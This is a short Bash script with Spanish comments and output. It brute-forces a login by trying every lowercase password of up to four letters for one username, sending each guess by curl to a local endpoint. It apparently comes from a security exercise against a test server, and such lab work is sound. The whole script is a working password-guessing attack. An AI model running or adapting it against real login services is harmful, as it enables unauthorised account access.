#!/bin/bash
USERNAME="Crisxd3"
ALFABETO="abcdefghijklmnopqrstuvwxyz"
MAX_LEN=4
API_URL="http://127.0.0.1:8000/login"

contador_intentos=0
resultado_final=""
inicio_tiempo=$(date +%s.%N)

generar_combinaciones() {
    local longitud=$1
    local total=${#ALFABETO}

    for ((i=0; i<total**longitud; i++)); do
        intento=""
        num=$i
        for ((j=0; j<longitud; j++)); do
            index=$((num % total))
            intento="${ALFABETO:index:1}$intento"
            num=$((num / total))
        done

        ((contador_intentos++))
        RESPONSE=$(curl -s -X POST "$API_URL?username=$USERNAME&password=$intento")

        echo "Intento $contador_intentos - $intento - Respuesta: $RESPONSE"

        if echo "$RESPONSE" | grep -q "Has ingresado correctamente"; then
            resultado_final="$intento"
            return 0
        fi
    done

    return 1
}

for ((len=1; len<=MAX_LEN; len++)); do
    if generar_combinaciones "$len"; then
        break
    fi
done

fin_tiempo=$(date +%s.%N)
tiempo_total=$(echo "$fin_tiempo - $inicio_tiempo" | bc)

if [[ -n "$resultado_final" ]]; then
    echo "Contraseña encontrada: $resultado_final"
else
    echo "No se encontró la contraseña"
fi

echo "Número total de intentos: $contador_intentos"
printf "Tiempo total transcurrido: %.4fs\n" "$tiempo_total"